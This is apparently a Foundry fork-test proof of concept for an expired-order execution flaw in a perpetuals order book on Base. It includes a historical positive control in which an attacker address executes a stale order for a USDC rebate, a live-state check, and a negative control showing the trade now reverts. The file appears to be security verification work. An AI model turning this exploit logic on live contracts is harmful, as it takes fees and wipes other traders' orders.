// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;
import {Test, console2} from "forge-std/Test.sol";

interface IPerpM {
    function getOrderBookAddress(uint24) external view returns (address);
    function getOracleUpdateTime(uint24) external view returns (uint256);
    function isPerpMarketClosed(uint24) external view returns (bool);
    function getPerpetualState(uint24) external view returns (uint8);
    function paused() external view returns (bool);
}
interface IERC20M { function balanceOf(address) external view returns (uint256); function approve(address,uint256) external returns (bool); }
interface IFactoryM { function owner() external view returns (address); function approvedExecutor(address) external view returns (bool); function brokerCount() external view returns (uint256); function isBrokerAllowed(address) external view returns (bool); function addBroker(address) external; }
interface ILobM {
    struct ClientOrder { uint24 iPerpetualId; int128 fLimitPrice; uint16 leverageTDR; uint32 executionTimestamp; uint32 flags; uint32 iDeadline; address brokerAddr; int128 fTriggerPrice; int128 fAmount; bytes32 parentChildDigest1; address traderAddr; bytes32 parentChildDigest2; uint16 brokerFeeTbps; bytes brokerSignature; address callbackTarget; }
    function postOrders(ClientOrder[] calldata, bytes[] calldata) external;
    function executeOrders(bytes32[] calldata, address, bytes[] calldata, uint64[] calldata) external payable;
    function orderCount() external view returns (uint256);
}
interface ITradeM {
    struct Order { uint16 leverageTDR; uint16 brokerFeeTbps; uint24 iPerpetualId; address traderAddr; uint32 executionTimestamp; address brokerAddr; uint32 submittedTimestamp; uint32 flags; uint32 iDeadline; address executorAddr; int128 fAmount; int128 fLimitPrice; int128 fTriggerPrice; bytes brokerSignature; }
    function tradeViaOrderBook(Order memory, address) external returns (bool);
}
contract PredictexForkTest is Test {
    address constant PERP = 0x38c4E93bac87b2fb96931dAB876Bb683D388f1A8;
    address constant USDC = 0x833589fCD6eDb6E08f4c7C32D4f71b54bdA02913;
    address constant LOB_FACTORY = 0x022B24680fEc37C8BD5a58eE7F1832b2C5653A59;
    uint24 constant PID = 100000;
    address constant TRADER = 0x000000000000000000000000000000000000bEEF;
    address constant ATTACKER = 0x000000000000000000000000000000000000c0DE;
    uint256 constant LIVE_BLOCK = 73543256;
    function _brokerPk() internal pure returns (uint256) { return uint256(keccak256("EX-30 local fork test-only broker; no value")); }
    int128 constant ONE = 18446744073709551616;
    uint32 constant FLAG_CLOSE_ONLY = 0x80000000;
    bytes32 constant DOMAIN_TYPEHASH = 0x8cad95687ba82c2ce50e74f7b754645e5117c3a5bec8151c0726d5857980a866;
    bytes32 constant TRADE_ORDER_TYPEHASH = 0xe5599e89712387846e6878c8cac8abdf5d6051ccbc4a6cfa5efe389720300ec8;
    bytes32 constant TRADE_BROKER_TYPEHASH = 0x1aae56290d242a9c761ca2ef80072ffe2a6171793ad9f88e04426b2acc5e730d;

    function _digest(ILobM.ClientOrder memory o) internal pure returns (bytes32) {
        bytes32 ds = keccak256(abi.encode(DOMAIN_TYPEHASH, keccak256(bytes("Perpetual Trade Manager")), uint256(8453), PERP));
        bytes32 sh = keccak256(abi.encode(TRADE_ORDER_TYPEHASH, o.iPerpetualId, o.brokerFeeTbps, o.traderAddr, o.brokerAddr, o.fAmount, o.fLimitPrice, o.fTriggerPrice, o.iDeadline, o.flags, o.leverageTDR, o.executionTimestamp));
        return keccak256(abi.encodePacked("\x19Ethereum Signed Message:\n32", keccak256(abi.encode(ds, sh, true))));
    }
    function _brokerDigest(ILobM.ClientOrder memory o) internal pure returns (bytes32) {
        bytes32 ds = keccak256(abi.encode(DOMAIN_TYPEHASH, keccak256(bytes("Perpetual Trade Manager")), uint256(8453), PERP));
        bytes32 sh = keccak256(abi.encode(TRADE_BROKER_TYPEHASH, o.iPerpetualId, o.brokerFeeTbps, o.traderAddr, o.iDeadline));
        return keccak256(abi.encodePacked("\x19Ethereum Signed Message:\n32", keccak256(abi.encode(ds, sh))));
    }
    function test_positiveControl_historicalExpiredRebate() public {
        vm.createSelectFork(vm.envString("FORK_URL"), 70410122);
        IPerpM perp = IPerpM(PERP);
        address lob = perp.getOrderBookAddress(PID);
        address broker = vm.addr(_brokerPk());
        vm.prank(IFactoryM(LOB_FACTORY).owner());
        IFactoryM(LOB_FACTORY).addBroker(broker);
        vm.prank(TRADER);
        IERC20M(USDC).approve(PERP, type(uint256).max);
        uint256 ots = perp.getOracleUpdateTime(PID);
        vm.warp(ots - 120);
        uint32 ts = uint32(block.timestamp);
        ILobM.ClientOrder memory o;
        o.iPerpetualId = PID; o.fLimitPrice = ONE; o.leverageTDR = 100; o.executionTimestamp = ts;
        o.flags = FLAG_CLOSE_ONLY; o.iDeadline = ts + 10; o.brokerAddr = broker; o.fTriggerPrice = 0;
        o.fAmount = -10 * ONE; o.traderAddr = TRADER; o.brokerFeeTbps = 0;
        { (uint8 v, bytes32 r, bytes32 s) = vm.sign(_brokerPk(), _brokerDigest(o)); o.brokerSignature = abi.encodePacked(r, s, v); }
        bytes32 d = _digest(o);
        ILobM.ClientOrder[] memory os = new ILobM.ClientOrder[](1); os[0] = o;
        bytes[] memory sigs = new bytes[](1);
        vm.prank(TRADER);
        ILobM(lob).postOrders(os, sigs);
        vm.warp(ots - 50);
        uint256 attBefore = IERC20M(USDC).balanceOf(ATTACKER);
        uint256 traderBefore = IERC20M(USDC).balanceOf(TRADER);
        bytes32[] memory ds = new bytes32[](1); ds[0] = d;
        (bool ok,) = lob.call(abi.encodeWithSelector(ILobM.executeOrders.selector, ds, ATTACKER, new bytes[](0), new uint64[](0)));
        console2.log("historical_block", block.number);
        console2.log("expired_call_ok", ok);
        console2.log("attacker_usdc_delta", int256(IERC20M(USDC).balanceOf(ATTACKER)) - int256(attBefore));
        console2.log("trader_usdc_delta", int256(IERC20M(USDC).balanceOf(TRADER)) - int256(traderBefore));
        assertTrue(ok, "call ok"); assertEq(int256(IERC20M(USDC).balanceOf(ATTACKER)) - int256(attBefore), int256(100000), "rebate");
        assertEq(ILobM(lob).orderCount(), 0, "order wiped");
    }
    function test_liveState_zeroOrders_staleOracle_closed() public {
        vm.createSelectFork(vm.envString("FORK_URL"), LIVE_BLOCK);
        IPerpM perp = IPerpM(PERP);
        address lob = perp.getOrderBookAddress(PID);
        uint256 oc = ILobM(lob).orderCount();
        uint256 ot = perp.getOracleUpdateTime(PID);
        bool closed = perp.isPerpMarketClosed(PID);
        console2.log("live_block", block.number);
        console2.log("orderCount", oc);
        console2.log("oracleUpdateTime", ot);
        console2.log("oracleAgeSec", block.timestamp - ot);
        console2.log("marketClosed", closed);
        console2.log("brokerCount", IFactoryM(LOB_FACTORY).brokerCount());
        console2.log("zeroBrokerAllowed", IFactoryM(LOB_FACTORY).isBrokerAllowed(address(0)));
        console2.log("approvedExecutor_attacker", IFactoryM(LOB_FACTORY).approvedExecutor(ATTACKER));
        assertEq(oc, 0, "zero orders"); assertTrue(closed, "closed"); assertTrue(block.timestamp > ot + 3, "stale > 3s");
    }
    function test_negativeControl_staleOracleRevertsBeforeRebate() public {
        vm.createSelectFork(vm.envString("FORK_URL"), LIVE_BLOCK);
        address lob = IPerpM(PERP).getOrderBookAddress(PID);
        ITradeM.Order memory o;
        o.leverageTDR = 0; o.brokerFeeTbps = 0; o.iPerpetualId = PID; o.traderAddr = TRADER;
        o.executionTimestamp = uint32(block.timestamp - 120); o.brokerAddr = address(0);
        o.submittedTimestamp = uint32(block.timestamp - 100); o.flags = FLAG_CLOSE_ONLY;
        o.iDeadline = uint32(block.timestamp - 1); o.executorAddr = ATTACKER;
        o.fAmount = -10 * ONE; o.fLimitPrice = ONE; o.fTriggerPrice = 0; o.brokerSignature = "";
        uint256 beforeAtt = IERC20M(USDC).balanceOf(ATTACKER);
        uint256 beforeTrader = IERC20M(USDC).balanceOf(TRADER);
        bytes memory cd = abi.encodeWithSelector(ITradeM.tradeViaOrderBook.selector, o, ATTACKER);
        vm.prank(lob);
        (bool ok, bytes memory ret) = PERP.call(cd);
        console2.log("stale_trade_ok", ok);
        console2.log("stale_trade_ret_len", ret.length);
        console2.log("attacker_delta", int256(IERC20M(USDC).balanceOf(ATTACKER)) - int256(beforeAtt));
        console2.log("trader_delta", int256(IERC20M(USDC).balanceOf(TRADER)) - int256(beforeTrader));
        assertTrue(!ok, "must revert closed/stale");
    }
}
